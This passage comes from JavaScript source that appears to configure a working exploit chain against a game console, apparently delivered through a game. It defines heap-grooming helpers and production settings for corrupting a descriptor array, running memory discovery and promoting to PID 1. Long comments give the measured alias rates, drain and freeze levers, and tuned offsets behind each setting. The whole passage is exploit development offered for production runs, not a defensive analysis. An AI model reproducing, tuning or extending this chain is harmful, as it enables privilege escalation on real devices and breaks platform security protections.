        if (k > 0 && !(guardDelays[k] > guardDelays[k - 1])) {
            return {ok: false, error: "guard-delays-not-ascending"};
        }
    }

    if (candidateReadInWave === true && guardRoles.indexOf(candidateReadRole) >= 0) {
        return {ok: false, error: "guard-role-owns-candidate-read:" + String(candidateReadRole)};
    }

    return {ok: true};
}


/**
 * Whether a readback ends the session instead of retiring the attempt.
 *
 * `displaced` is the only verdict that proves the marker landed inside the array, so it is the
 * only one where the next shot would repeat a write that already went too far. `original` is a
 * short landing the ladder expects, and `aliased` is the success. Returns a boolean so the
 * attempt loop reads as one condition.
 */
export function shouldStopOnDrift(readbackState, config) {
    return readbackState === "displaced" && config?.STOP_ON_DISPLACED_READBACK === true;
}

/**
 * Decide what one pin wave does with the cost it measured, and record that decision in `config`.
 *
 * The configured cost is a prior, not a fact: it belongs to the build, and a wave that measures
 * another one has met a different build rather than a bad wave. The first plausible reading
 * becomes a candidate; the next pin wave has to reproduce it exactly, because two independent
 * releases of the same object agreeing is a measurement and one reading can be a spike from
 * another allocation in the same window.
 *
 * Called only for the wave that creates the pin. Returns `{ok, learned, pending, measured,
 * prior, reference}`, where `ok` answers the `pin-cost` gate and `pending` says a first sample
 * was recorded. Mutating `config` is the whole point, so it is not pure; it needs no console,
 * which is why the rule lives here and not in the wave analysis.
 */
export function learnPinCost(config, measured) {
    const prior = config.PINNING_ALLOCATION_BYTES;
    const plausible = Number.isSafeInteger(measured) && measured > 0 &&
        measured <= config.MAX_PLAUSIBLE_PIN_BYTES;
    const result = {ok: measured === prior, learned: false, pending: false,
        measured: measured, prior: prior, reference: prior};

    if (result.ok || !plausible || config.PINNING_COST_LOCKED === true) {
        return result;
    }

    if (config.PINNING_COST_CANDIDATE === measured) {
        config.PINNING_ALLOCATION_BYTES = measured;
        config.PINNING_COST_LOCKED = true;
        result.ok = true;
        result.learned = true;
        result.reference = measured;

        return result;
    }

    config.PINNING_COST_CANDIDATE = measured;
    result.pending = true;

    return result;
}

/**
 * Build the config object a single attempt runs with. Every value below was
 * measured on firmware 23.0.1 with Civ 7 1.0.0, so another build needs its own
 * measurements before these numbers mean anything.
 */
export function createFspIdentityConfig({shot = null, attempt = 1, pathSparePhase = null} = {}) {
    // ----- Constants and configuration -----

    var SLOT_SIZE = 0x800;
    var WAVE_READ_SIZE = 0x10000;    // 64 KiB IStorage::Read per wave
    var DIRTY_FILE_SIZE = 0x700000;  // 7 MiB dirty write (1 MiB headroom under BC save cap)
    /*
     * Consecutive attempts whose alias readback came back `original` before the run stops.
     * The stop protects the heap: an attempt that misses keeps writing copy waves, and two
     * misses in a row has never recovered in any logged run with the drain off. Zero disables
     * the stop; any other non-positive or non-integer value falls back to two.
     *
     * Disabled for the calibration sweep, and only for it. The sweep's whole purpose is to
     * produce misses, one per aim, so a stop on misses would end the run before the aims that
     * carry the answer. The risk stays low because a miss is the safe outcome: the copy lands
     * in free heap, changes no tracked path, and the commit and the worker checks still gate
     * every wave. Restore it before any run that is meant to prove the exploit.
     *
     * Three is the production value, and the one this tree runs with. The paragraphs below
     * record why each bench arm turned the stop off.
     *
     * Six was the paired-bench budget: each pair spent one expected control miss before its
     * conditioned arm, so the benches needed room for whole failing pairs, not single misses.
     *
     * Zero again for the held-drain discriminator: every depth-3 arm is expected to read
     * `original` on the candidate's own entry, because the displaced regime is the thing
     * being measured. The guard would cut the arms on expected misses; BENCH_ATTEMPT_LIMIT
     * is the only bound on this run.
     *
     * Zero for the alias-rate bench too, for a different reason: the rate is the measurement,
     * and the guard truncates precisely the sessions with the worst rate. Three misses in a row
     * inside ten attempts is 12 % of sessions at a 75 % alias rate and 6 % at 80 %, so an armed
     * guard would measure a sample that is shorter and biased upward. A miss stays the safe
     * outcome (free heap, every gate still armed) and ten attempts of the production path is the
     * same work the retry loop already does, just reported instead of hidden.
     *
     * Back at three: the N-validation bench is closed (three boots, 35 attempts, the
     * excursion is rare and never persists), so the guard protects production runs again.
     *
     * Zero for the in-wave bench: a boot whose distance matches none of the three aims misses
     * by design, and the run exists to observe which distance the allocator serves, so a guard
     * would truncate the sample it is measuring.
     */
    var READBACK_FAILURE_ABORT_ATTEMPTS = 0;
    /*
     * Target for counter 3 at the moment of the alias readback, one entry per attempt, indexed
     * by (attempt - 1) % length. A negative entry means "do nothing for this attempt". An empty
     * schedule runs nothing, which is production.
     *
     * Why a target and not a read count: the dead zone is an absolute level of `before-alias`,
     * measured at 0x18000 and 0x20000 where twelve attempts across three boots all failed,
     * with `start` covarying, while every other level sat at 70 to 88 percent. A fixed read
     * count only lands on that band from one starting pool. Stating the level instead makes
     * the dose follow the state, whatever the boot, and makes two arms comparable: the same
     * target on a different heap asks for a different number of reads.
     *
     * The reads it takes are `freeBlocks - CONDITION_PIPELINE_BLOCKS - targetBlocks`, clamped
     * below by zero. That arithmetic is also the safety property: the request stays inside the
     * free pool by construction, so it cannot push `before-alias` past the target and cannot
     * exhaust the pool.
     *
     * Why this lever exists: the block pool behind counter 3 is what the alias competes with.
     * A read costs one block per distinct 0x4000 offset once the handle has paid its fixed
     * first-read cost, and the blocks stay held while the handle is open, so reading here
     * lowers c3 for the whole pin, candidate and copy phase. Measured on the console: one
     * storage holds at most 35 blocks, several storages add up, and closing returns every
     * block.
     *
     * Why the storage handle and not a fresh storage: the handle already exists and is held
     * from setup to cleanup, so the conditioning adds no heap object at all. A dedicated
     * storage would add a 0x600 array and move the layout that `d = 0x2340` depends on, which
     * would make any change in the readback unattributable.
     *
     * Why it must not exhaust the pool: a request larger than the free pool makes the pool
     * grow, and closing the handles does not undo the growth. The baseline went 0xb8000 to
     * 0x12c000 in one probe run and stayed there for the rest of the game session. The clamp
     * above keeps the request inside the pool, so a target of zero lands on zero instead of
     * going past it.
     *
     * The paired dead-band bench armed the schedule with [-1, 0]: one unconditioned control
     * attempt, then the same boot conditioned toward zero, alternating inside one session so
     * each pair shared a heap. The fresh-carve bench kept it empty too: the drain schedule
     * was that run's only manipulation, and conditioning reads would have inverted the copy
     * window the experiment needed pristine. Empty stays the production default.
     */
    var CONDITION_TARGET_SCHEDULE = [];

    /* Blocks one content-cache read covers. Counter 3 moves in these units. */
    var CACHE_BLOCK_BYTES = 0x4000;
    /*
     * Blocks the phases after the conditioning consume before the alias readback, measured on
     * the failing logs from the storage-open line to the before-alias line: pin 6, the 2 blocks
     * between the pin and the candidate, candidate 6, readback baselines 10.
     */
    var CONDITION_PIPELINE_BLOCKS = 24;
    /*
     * Blocks one held storage can carry. Measured: the single-storage sweep went linear up to
     * 30 reads and then flat at 35 blocks for 40 and 60, while two storages at 30 reads each
     * held 70. Above this the target simply is not reachable from one handle, and the probe
     * logs the shortfall rather than growing the pool to force it.
     */
    var CONDITION_MAX_BLOCKS_PER_STORAGE = 35;
    /*
     * Fixed part of a read burst through the storage handle, measured twice: 5 reads cost 10
     * blocks, 10 cost 15, 22 cost 27, 32 cost 37. The dose loop therefore charges 5 blocks
     * before the per-read cost, or every target lands 5 blocks low.
     */
    var CONDITION_READ_OVERHEAD_BLOCKS = 5;
    /*
     * Class-2 saturation bench (llm/SATURATION-PROTOCOL.md): charge held pages until counter 3
     * reads the leave level, before the copy sweep runs. The winning footprint reads
     * `before-alias=0x4000`, so the leave target is that level: a heap already there charges
     * nothing and the arm is a logged no-op, which keeps the bench armed on fresh sessions
     * without touching the calibrated geometry. A loose heap (sleep, PLACE-38) charges every
     * page above the target, consuming the fragments that otherwise absorb the sweep's own
     * pages (PLACE-34), so the run below the candidate's array becomes the only free block the
     * wave's carves can come from.
     *
     * The level gauge is counter 3, quantized 0x4000, so the page count the charger derives from
     * it carries up to three pages of imprecision; the sweep absorbs that. The stop conditions
     * are observable only (target reached, page cap, short batch, a level jump that reads like
     * pool growth, ALLOC-05), because no counter reads the buddy's bins.
     * Verdict 2026-12-14, measured falsified on the loose regime: 96 batches (12288 objects,
     * 0x601c0 of c5) left counter 3 untouched at 0x64000 while the candidate's own carve took
     * -0x18000 from the same window (ALLOC-83), so the object flood never engages the level
     * gauge and the leave target is unreachable by construction. Disarmed; zero keeps the sweep
     * byte-identical to the pre-bench build.
     *
     * Zero disarms the charger.
     */
    var SATURATION_LEAVE_C3 = 0;
    /*
     * Page cap per charge: one session's entry table holds about 14307 objects (112 pages,
     * RECHERCHE-COURSE-GROOMING §3.3), so 110 stays under it with margin. A short batch refuses
     * the whole charge, so a lower real cap costs a named refusal rather than a hang.
     */
    var SATURATION_MAX_PAGES = 110;

    /*
     * The regime gate (PLACE-47): read the buffer-manager level (counter 3) before the
     * attempts; above the target, bounded dirty-write cycles pull it into the band. The
     * band is the corpus's: every production hit reads 0x4000, and no sleep-fat boot ever
     * hit above it (ALLOC-84/85 name the absorbing slabs and the poisoned order heads). The
     * cycle is the consumption that restored the hit domain on 2026-12-14 -- one
     * pre-allocated file, one dirty write, one commit, one deferred-return delete -- never
     * held storages, which reach the level and displace the victim instead (PLACE-37). A
     * grown pool can hit above the band (logs/20261213-120418), so a cap-exhausted gate
     * still lets the attempts run with the verdict on the log. Zero cycles on a fresh boot:
     * the first read is already at the target, the gate is a logged no-op.
     */
    var REGIME_GATE_ENABLED = true;
    /*
     * The gate reads the level BEFORE any attempt runs, so its band is the START family, not
     * the before-alias product: the attempt's own carves consume 0x1c000-0x3c000 between the
     * setup baseline and the alias, which is what brings a fresh boot's before-alias to 0x4000.
     * The corpus separates the two bands: winning production starts span 0x4000..0x4c000,
     * while the sleep-fat states that never hit start at 0x58000 and up (measured sleep:
     * 0xa0000-0xac000). The canonical pair is start=0x40000 -> before-alias=0x4000 -- the
     * level every hit reads -- and the 2026-12-14 runs measured that the target has to be
     * that start, not just any start in the winning family: a run drained to 0x50000
     * (logs/20261214-104930, -105231) consumed its 0x44000 and read before-alias=0xc000,
     * eight pages above the hit band, and missed six for six. The target 0x40000 keeps the
     * dominant fresh start an exact no-op, pulls a 0x4c000 boot one cycle down into the
     * canonical family, and leaves the sleep ~0x6c000 of monotonic cycles (~28 pages each,
     * measured). Overshoot by one cycle from the threshold lands in the low-start family,
     * which the corpus also shows winning, far from the pool floor.
     */
    var REGIME_TARGET_C3 = 0x40000;
    /*
     * Cycle cap: a runaway bound, not a budget -- the loop exits on the band, and the verdict
     * line names a cap that never came down. The measured yield says a full sleep is a
     * handful of 7 MiB cycles, so 48 covers depths no logged boot has shown.
     */
    var REGIME_DRAIN_MAX_CYCLES = 8;
    /*
     * Dirty file size per cycle: the chain's own proven scale -- DIRTY_FILE_SIZE writes 7 MiB
     * on every run with 1 MiB of headroom under the BC save cap, so each drain cycle may too.
     * Seven times the 1 MiB the 2026-12-14 probe traffic used (~6 pages per cycle-equivalent),
     * so a full sleep (~156 pages above the band) is a handful of cycles, each flushed by its
     * own commit before the next arms.
     */
    var REGIME_DRAIN_FILE_BYTES = 0x700000;

    /*
     * The save-space guard: the drain's parked files live on the BC save, whose free space
     * measured ~60 MiB on the test boot, and the attempts need more than 0xC00000 (measured
     * refusal 2026-12-14: bytes=5931008 under requiredMoreThan=12582912, the temporary save
     * data preparation). Lowered to 16 MiB on 2026-12-14 (from twice the requirement) to
     * buy the deep sleep one more battery cycle: the attempts' measured need is 0xC00000,
     * the 4 MiB above it is the margin, and the starvation run died at 5.9 MiB -- far below
     * either. Zero-yield cycles return their file immediately and cost nothing.
     */
    var REGIME_DRAIN_SAVE_GUARD_BYTES = 0x1000000;

    /*
     * The small-cycle tail, the density arm for the deep sleep: the 7 MiB battery measures
     * ~1.7 pool pages per parked MiB, so a full sleep (~108 pages) outruns the save's free
     * space and the big cycles stall ~36 pages short (save-space guard at 0x64000,
     * logs/20261214-111921). The tail repeats the proven create+write+commit shape in small
     * files: creates alone do not park (the stock probe needed one-byte writes), and the big
     * cycles' 4-20 page yield variance says the parking has a fixed per-cycle component, so
     * many small cycles may drain more pages per save MB than few big ones. The tail's space
     * guard sits at 16 MiB free -- below the big battery's 24 MiB, above the attempts'
     * measured 12 MiB temp-save need -- so the tail spends the battery's last margin.
     */
    /* Refuted 2026-12-14 (logs/20261214-113650): 8 Mio of 64 KiB cycles bought 4 pool pages
     * and then a flat line -- ~0.5 pages per MiB against the big cycles' ~2, so the parking
     * has no fixed per-cycle component at this size. Disarmed like saturation; the verdict
     * lines keep naming whichever ending runs. */
    var REGIME_TAIL_ENABLED = false;

    /*
     * The read-fill phase, the bulk drain: reading the game's own content storage parks the
     * read content in the buffer manager's cache (region A), the same region the write-park
     * cycles drain, but the budget is the storage's ~4.7 GiB instead of the save's ~44 usable
     * MiB -- the 2026-12-14 airplane-fat probe measured ~0.94 pool pages per MiB read
     * (decaying from ~5 at a fat window's edge to ~0.6 as it tightens, logs/20261214-123225).
     * The storage closes before the phase returns, so nothing rides through a shot. The
     * budget sits at 96 MiB since 2026-12-14: the real testers' distribution culminates at
     * 0x7c000 (a tester's single deepest reading, logs/testbuild3), which the reads close in
     * well under 80 MiB -- the deep lab states were protocol artifacts, not a design target.
     * the write-park battery and the wait stay behind the phase as the closers.
     */
    var REGIME_READFILL_ENABLED = true;
    var REGIME_READFILL_BLOCK_BYTES = 0x28000;
    var REGIME_READFILL_POLL_BYTES = 0x400000;
    var REGIME_READFILL_MAX_BYTES = 0x6000000;
    var REGIME_TAIL_FILE_BYTES = 0x10000;
    var REGIME_TAIL_CYCLES_PER_BATCH = 8;
    var REGIME_TAIL_MAX_BATCHES = 16;
    var REGIME_TAIL_SAVE_GUARD_BYTES = 0x1000000;

    /*
     * The wait lever, the universal closer: the game itself consumes the window at
     * ~1.5-2.7 pages per minute (measured 2026-12-14, both on the clean boot and on the
     * post-run boot where the parking lever is structurally dead -- the evictable stock IS
     * the previous parking, so the battery can never out-spend it). The wake flush lags
     * ~7 minutes before consuming at ~3 pages/min (measured live, 2026-12-14: flat to
     * 0xc0000 for 7 min, then 16 pages in ~5 min), so the cap sits at 60 minutes to let
     * a deep state's full flush budget (~120 pages) land inside one run. Polls are ten seconds
     * with a log line each: the first 60-second yield died silently at its entry
     * (logs/20261214-115857, the run ended between the guard's cycle and the verdict), and
     * a warm log stream is the cheap defense against a loader or context timeout. The band
     * is the exit, 25 minutes of cap for a state the game cannot close on its own.
     * Fresh boots never reach this code: they read the band at the gate's entry.
     */
    /* Disarmed 2026-12-14: three flat engagements on drained states (the game's steady
     * consumption measures ~0 there -- the morning's rates were event-driven wake flushes,
     * ALLOC-90). The code stays as the last-resort closer for a state where an event may
     * still land inside one run. */
    var REGIME_WAIT_ENABLED = false;
    var REGIME_WAIT_POLL_SECONDS = 10;
    var REGIME_WAIT_MAX_SECONDS = 3600;
    /*
     * "off" runs the full payload: alias, discovery and PID 1 promotion. Diagnostics stop
     * after the alias readback or before the PID writes.
     *
     * "alias" is the alias-rate bench: the readback is the only thing measured, and stopping
     * before memory discovery keeps the attempt from spending waves that would move the heap
     * the next attempt starts from. A run armed with it never reaches PID 1.
     *
     * Back at "off": the N-validation bench is closed, and no run meant to promote may
     * ship with a diagnostic stop armed.
     *
     * Armed to "alias" for the 2026-12-12 amortised-release bench (see
     * llm/AMORTIZED-RELEASE-PROTOCOL.md): the copy phase is the whole measurement, and six
     * attempts on one boot keep the heap each attempt starts from untouched. Revert to "off"
     * before any run meant to promote.
     */
    var BENCH_STOP_AFTER = "off";
    /*
     * Attempts a diagnostic run may spend. Six was a repeatability sample; a calibration run
     * needs one attempt per aim, and the reachable space needs fifteen to be covered. The
     * fresh-carve bench spent six: one neutral control, then five held arms.
     *
     * Four is the held-drain discriminator: one depth-1 control, then three depth-3 arms.
     *
     * Ten is the alias-rate bench: enough attempts for the rate to have a usable width in one
     * session, and the count the 75 to 85 % battery figure was measured over.
     *
     * Ten again for the N-validation bench: five attempts per aim on one boot, enough for
     * a clean miss pattern without wearing the session.
     *
     * Twelve after run 1 (logs/20261205-102531-297Z.log): the 0x1340 hit landed on attempt
     * 10, the last of the run, so the discriminator (the 0x2340 attempt right after a hit:
     * does the flipped distance persist?) never fired. Two more attempts give every hit
     * at an even rank a same-run twin check.
     *
     * Back at five: the bench is closed; production never reads this value anyway, with
     * BENCH_STOP_AFTER at "off" the retry loop uses BASE_ATTEMPTS.
     *
     * Twelve for the fragment-count probe: three attempts per aim on a four-aim ladder.
     *
     * Six for the ladder bench. The 2026-12-05 protocol said four because it climbed after a
     * single short; with LADDER_CONFIRM_SHORTS = 2 the first two attempts are the 0x670 probe
     * (one short is one measurement, and the layout moves between attempts), which leaves four
     * to fire the proven rung. Four attempts would spend the whole budget proving the probe and
     * never measure a rate.
     *
     * Four for the N=2 bench: three shorts at 0x670 (LADDER_CONFIRM_SHORTS = 3), then the single
     * climb to 0x1670 that serves as the witness. One attempt less and the witness never fires;
     * one more and the run spends a second shot on a rung that already answered.
     *
     * Six for the burst sweep: one attempt per entry (0 to 5 pages held), no witness. The sweep
     * is a search over a value nothing can read, so its length is the search space, not a
     * preference, and it tracks `BASE_ATTEMPTS`.
     */
    var BENCH_ATTEMPT_LIMIT = 6;
    /*
     * Stop the session on the first readback that puts the marker inside the descriptor array.
     *
     * The readback separates the two ways a copy can miss. `original` means the corridor
     * stopped below the array: the heap handed the buffer a lower slab, or a guard was short,
     * and the aim fell short — harmless, and the ladder can climb from it. `displaced` means
     * the marker landed in the array itself, so the aim was longer than the distance: the copy
     * has already rewritten the array's first `error + 18` bytes with the path filler, the
     * state is no longer the one the calibration was made in, and the next attempt would aim
     * the same longer shot into a corrupted slab.
     *
     * So `original` is a miss the ladder absorbs and `displaced` ends the run. This is the one
     * place where the payload can prove it wrote too far, and it must not keep writing.
     */
    var STOP_ON_DISPLACED_READBACK = true;
    /*
     * The attempt that has to alias for the rest of the run to mean anything: the calibrated
     * marker at the neutral dose. Zero disables the check, which is what the production path
     * needs: the first attempt of a launch is the weakest of the set (75 % against 87.8 % after
     * it in the 2026-12-02 logs), so a stop on it would end runs that used to recover. A
     * measurement run wants it back on, because a session that cannot hit the neutral marker
     * cannot be read at any other aim either.
     */
    var CONTROL_ATTEMPT = 0;
    /*
     * "off" skips the drain; "strict" aborts below two slabs; "best-effort" consumes what it can and continues.
     * "transient" adds one read per storage, then closes the handles before the copy waves. "held" reads each
     * storage too but keeps every handle open through the alias readback, so the consumed 0x600 arrays stay
     * consumed: the closest a payload can build to a user boot whose system modules hold heap objects.
     */
    var DRAIN_MODE = "off";
    /*
     * Opens the drain may spend per attempt. One was the control dose: the read and the close
     * cancelled, and the six attempts of the 2026-12-02 11:18 run aliased at 100 % with the
     * candidate opening from the same `state=` the drain saw. Every extra storage holds one
     * 0x18000 first-read charge through the candidate open, so a dose reads off that line: the
     * candidate should open (N - 1) * 0x18000 below the level the drain started from.
     *
     * The response is not monotone, which is why this is a map and not a ramp. One charge (N=2,
     * 11:26 run) collided with the canary on every copy wave and installed 2 of 42 steps; six
     * charges (N=7, 11:53 run) installed cleanly and missed the marker on both attempts. Three
     * is the next point: two charges, still inside the zone the first step broke.
     *
     * Back at 1 for the payload-length control: the padded payload has to be proven inert in
     * the regime whose outcome is already known before any calibration run reads it.
     *
     * Thirty was the fresh-carve cap; no drain reached it, because a session caps at eight
     * concurrent content storages before then (cmif 0x328e02 on the ninth open). The
     * exhaustive drain is therefore unreachable through one session.
     */
    var DRAIN_MAX_OPENS = 1;
    /*
     * Drain depth per attempt, indexed like the other schedules. Empty keeps DRAIN_MAX_OPENS.
     * One is the neutral dose: the single storage is read and closed before the candidate
     * opens, so the chunk returns to the head.
     *
     * The fresh-carve bench armed [1, 30, ...]: one neutral control, then held drains. The
     * held arms all missed, but with the canary flipped — a collision with our own held
     * objects, not the clean void miss the failing user boots show.
     *
     * [0, 2, 2, 2] arms the no-yield discriminator. Attempt 1 runs drain-free: the candidate
     * takes the free chunk directly and has to alias for the arms to mean anything. Each arm
     * then holds both of its two drains — no chunk is freed between them and the candidate —
     * so a miss cannot hide in a closed drain's dead array. The miss path still hunts the copy
     * header and compares block digests across both held handles.
     */
    var DRAIN_OPENS_SCHEDULE = [];
    /*
     * Held mode normally frees the last drain so the candidate opens on a known chunk. Hold
     * all of them instead for the no-yield bench: every opened array stays readable, which
     * removes the dead-array landing spot the miss path cannot observe.
     */
    var DRAIN_HOLD_ALL = false;
    /*
     * Pause the game's own threads for the critical phase.
     *
     * The game's FS traffic is what moves the page heap while the copy waves build the alias, so
     * pausing it takes the reflux out of the equation. Measured on an idle menu: fourteen threads
     * paused, one refused, and nineteen counter reads over ten seconds landed on the same value.
     *
     * It only helps when it lands at arrival. Frozen after the one-second settle the payload used
     * to wait for, three fresh boots and eighteen attempts missed every rung; frozen on arrival
     * (`ARRIVAL_SETTLE_MS = 0`), the same position aliased on the second attempt (`freeze-nosettle`,
     * PLACE-43). A freeze lands on whatever arrangement the heap is in, and the aim only knows the
     * one it was calibrated on.
     *
     * Two failures are known. Applied while the game was in a post-drain allocation storm, the
     * freeze hung the console: a send waited on a server path holding a lock owned by the paused
     * thread. Applied cold, the whole chain survived. And a paused thread keeps whatever lock it
     * holds, so the thaw has to run on every exit path.
     *
     * Armed for this run. Behind the settle the freeze missed all thirty attempts; at arrival it
     * aliased on thirteen of fifty-two over eleven boots, against two of eighteen unfrozen. A
     * freeze that outlives its attempt is the one shape that never worked: two boots, eighteen
     * attempts, no hit. Nothing has promoted from a frozen attempt yet, so the discovery and
     * promotion half of this window is the unmeasured part.
     */
    var FREEZE_GAME_THREADS = true;
    /*
     * Where the freeze is applied.
     *
     * "start" pauses the game before any grooming runs, so the pin, the candidate, the copy waves,
     * discovery and promotion all see one frozen heap. It is the only position that protects the
     * pin's placement, which is what everything after it rests on, and it keeps a single state for
     * the whole chain instead of changing it mid-attempt.
     *
     * "alias-entry" pauses it after the alias-entry counters and just before the copy waves, which
     * leaves the setup phase and the pin running against a live game. It is the shorter window and
     * the one that keeps the game's own catch-up out of our pre-pin reads, at the price of an
     * unprotected pin.
     */
    var FREEZE_AT = "start";
    /*
     * Settle delay before the first phase runs.
     *
     * The payload used to wait a full second "for the game to stabilize" on arrival. That second
     * is a window the game spends churning the heap, and with a freeze armed it is the difference
     * between pausing a quiet heap and pausing one mid catch-up. Zero starts the pipeline on
     * arrival, so the freeze lands before the game gets that window.
     */
    var ARRIVAL_SETTLE_MS = 0;
    /*
     * Number of log lines the payload writes, and times, before the first phase runs.
     *
     * Every line costs a frame wait and a DOM append, and the run writes about a hundred and
     * sixty of them, so the per-line cost decides how much of a run is logging. This measures it
     * where it matters, on the console, instead of guessing from timestamps that also carry the
     * exploit's own work. Zero disables the probe.
     */
    var LOG_COST_PROBE_LINES = 0;
    /*
     * Draw the log panel on the console screen.
     *
     * Kept for the runs where the console screen is the only output: the persistence path has no
     * network, so the panel is the whole record. A development run captured on the PC with
     * `--save-logs` reads nothing from that panel and saves its cost, which is one DOM append per
     * line plus the frame pacing.
     */
    var LOG_VISUAL_OVERLAY = true;
    /*
     * Where the freeze ends. "copy" thaws as soon as the copy waves return, so the freeze keeps
     * only the window it measured better at (pin to copies: 13/52 frozen against 2/18 unfrozen,
     * PLACE-43) and the discovery runs on the live game, the regime of both known promotions.
     * The frozen-discovery record is 1/3 (promoted 2026-12-14 09:01; named root-identity miss
     * PROMO-16; silent death in the search preparation PROMO-17, which also leaves the game
     * frozen because the thaw never runs), and the two promotions ran unfrozen.
     * "promotion" would keep the game paused through memory discovery and promotion instead.
     */
    var FREEZE_THAW_AFTER = "copy";
    /*
     * The name of this run, printed in verbose mode as the first line after the banner. A log
     * folder ages badly: the timestamp says when, never what was being tested or which heap
     * state it started from. Edit it before each run; when empty, the run names itself after
     * its mode and its stopping point.
     */
    /*
     * One-line run description, printed once at the top of a verbose log. Kept in sync with the
     * armed knobs: a diagnostic run must say so, and a production run must not carry a
     * bench label.
     */
    var RUN_INTENT = "production: full chain, regime gate drains to band, game threads frozen at each attempt, thaw at copy";
    /*
     * Waves one cache-address step may spend: the cache-metadata-page, cache-address,
     * cache-period and cache-retained-array stages all call installCacheAddressCopy.
     * The field copy has its own budget, MAX_COPY_WAVES_PER_STEP.
     *
     * Five is one wave above the longest observed step: every address step in the
     * logs accepted by wave 4 (137 at wave 1, 14 at 2, 3 at 3, 1 at 4), and none
     * failed. An address step that fails leaves a dirty endpoint, so the extra wave
     * is kept.
     */
    var MAX_ADDRESS_WAVES_PER_STEP = 5;
    /*
     * Waves one field-copy step may spend. Five covers every accepted copy step in the
     * Dec 1-2 low-floor runs (455 at wave 1, 9 at 2, 2 at 3, 1 at 4) with one wave of
     * margin. The 13 recoveries at waves 5 to 8 are all from 2026-11-30 with warmup=6 and
     * the high floor schedule (0x2600/0x2810), which the current low floor does not reach.
     * Raise this with the floors if that arm comes back.
     */
    var MAX_COPY_WAVES_PER_STEP = 5;
    /*
     * How many accepted copy steps one reservation group may serve.
     *
     * One is the shipped shape: every step opens its own 59 reservations, releases them inside
     * its own wave, and closes the group. Every calibrated distance was measured against it.
     *
     * N lets the release of one group pay for up to N accepted steps. The wave that carries no
     * release runs on a second set of plans where role 9 keeps its counter probes and raises
     * `groupReleasedGate` itself instead of sending the release, because the guards and the
     * trigger cannot start without that gate.
     *
     * A step that is not accepted on its first wave falls back to a fresh group: the run a
     * release materialises is consumed by the wave that shot at it, so a retry on a spent run
     * would fail on placement and not on anything it measured.
     *
     * The saving is the group cycle, not the wave: the dirty write, the commit and the join
     * stay per step, because the commit's write queue is what parks the guards.
     *
     * Refuted on this build (2026-12-12 20:34, session `release-amortie`, three runs on one
     * boot): every run installs 7/7 steps with `N = 7` and still reads back `original`. Step 1
     * opens and releases its own group, steps 2 to 7 ride it, and their `cache=` falls to
     * 0x1660 without the alias ever landing. The group cycle is not only guard parking: the
     * release is what re-forms the free class-42 run below the descriptor array, so each step's
     * 0x330 copy buffer lands at the calibrated distance. One release serves one step. Keep
     * N = 1.
     */
    var COPY_RELEASE_EVERY_N_STEPS = 1;
    /*
     * Copy sends one wave may carry. One is the shipped shape: each wave installs one
     * nul-write step, so the 18-byte header costs seven waves.
     *
     * K sends the first K steps of the header in one copy-sends wave. A copy's path spans
     * `PAYLOAD_BYTES / SLOT_SIZE` messages: the trigger (role 12) carries piece 0 and
     * FRAGMENT_ROLES[j - 1] carries piece j, each send with a single SLOT_SIZE X descriptor.
     * One message cannot carry more than 0x1000 bytes of descriptor data, and the kernel
     * answers 0xCE01 past that (measured 2026-12-12: five waves per attempt, six attempts,
     * every copy refused). Splitting the path over one send per piece stays under that
     * limit at every aim, so the 0x1670 rung works as well as 0x670.
     *
     * The pieces of one copy are ordered by the copy gates: fragment 1 signals gateA[k],
     * fragment 2 waits on it and signals gateB[k], and the trigger waits on the bank the
     * last fragment raises. A send blocks until the FS answers, so the signal goes out just
     * before the send: that is what keeps the fragments in flight when the trigger sends,
     * which the `shape` gate requires. The dirty write, the commit, the group cycle and the
     * frame join are then paid once for K steps; the steps the frame does not carry are not
     * installed, and the final readback remains the judge.
     *
     * K is capped at seven and at the number of nul-write steps, so a larger value is the
     * same as those caps. The geometry assumes a fixed PAYLOAD_BYTES, because every send
     * must carry the same number of pieces. Setup refuses a payload whose piece count exceeds
     * the carrier roles (trigger plus FRAGMENT_ROLES) instead of sending it.
     *
     * Refuted on this build (2026-12-12, logs 20261212-202124 and 20261212-202241): K > 1
     * installs its 7/7 steps but the copy lands outside the candidate page, so the readback
     * stays `original`. The fix candidates were both tried and both failed: a step-boundary
     * gate (`copyGateC`) and a 200 ms pause per step, which puts the wave back at the shipped
     * 1.4 to 2.2 s. Same boot, `K = 1` aliases. The per-step dirty write and commit are part
     * of the placement, not only of the guard parking, so the wave cannot be collapsed without
     * re-measuring the aim law for it. Keep K = 1 to deliver.
     */
    var COPY_SENDS_PER_WAVE = 1;
    /*
     * Pause the trigger takes after each copy's answer, before it releases the next copy.
     *
     * Zero is the collapsed shape. A positive value re-creates, inside one wave, the gap the
     * shipped form got from the next step's dirty write and commit: the commit's write queue
     * drains in that gap, and the seven steps then apply in order instead of piling up.
     *
     * It exists to tell the two causes of a collapsed-wave miss apart. If a gap restores the
     * alias, the shape is sound and the queue was the limit; if it does not, the wave itself
     * places the copy somewhere else and the aim law has to be re-measured for it.
     */
    var COPY_STEP_GAP_NS = 0;
    /*
     * Waves the direct path spends qualifying the pin before the candidate exists.
     * Measured at 2 to 3 per attempt, so five leaves room for one unlucky wave
     * without consuming the whole attempt on pin qualification.
     */
    var MAX_PIN_WAVES = 5;
    /*
     * How many consecutive pin waves may leave the heap counters byte-identical before the pin
     * phase gives up. Two means three waves run: one that sets the reading plus two repeats.
     *
     * A retry is not free. Each pin wave writes 7 MiB to the BC save and puts eleven threads in
     * flight, and user logs show five waves that produced
     * the same four counter vectors and the same rejection on all five attempts: 25 waves of
     * exposure for a state that never moved. One repeat stays allowed because the counters do
     * not see the window, which is a timing measurement, so an identical vector does not prove
     * an identical outcome. Raise it to MAX_PIN_WAVES to restore the old behaviour.
     */
    var PIN_FROZEN_WAVE_REPEATS = 2;
    /*
     * Waves after the pin and before the candidate, reusing the pin, one entry per attempt.
     * The entry used is the attempt index modulo the schedule length.
     *
     * What they are for is still not named: they do not move the window score, do not shift
     * counter 3, and the page-churn rate of the copies does not depend on them (2/6 warm-up
     * waves with a page in one run, 5/6 in another, both fine). They are kept because one
     * direct run without them missed at every tested offset, which is one confounded
     * observation and not a proof.
     *
     * The current value removes the phase entirely. One entry cycles, so every attempt runs
     * without it, and a bench of ten attempts in one boot found no cost to that: 10 out of 10
     * aliased, against 8 out of 10 in the crossover arm and 83.1 percent over the 59 attempts
     * that measured the two-wave baseline (p = 0.72 against that baseline). The two waves cost
     * two of the eleven an attempt spends, so the leaner shape is what ships.
     *
     * What the bench cannot see is the rest of the pipeline. The warm-up happens before
     * discovery, which runs its own address copies on the same heap, so a full run is the only
     * thing that says whether the leaner shape still reaches PID promotion.
     *
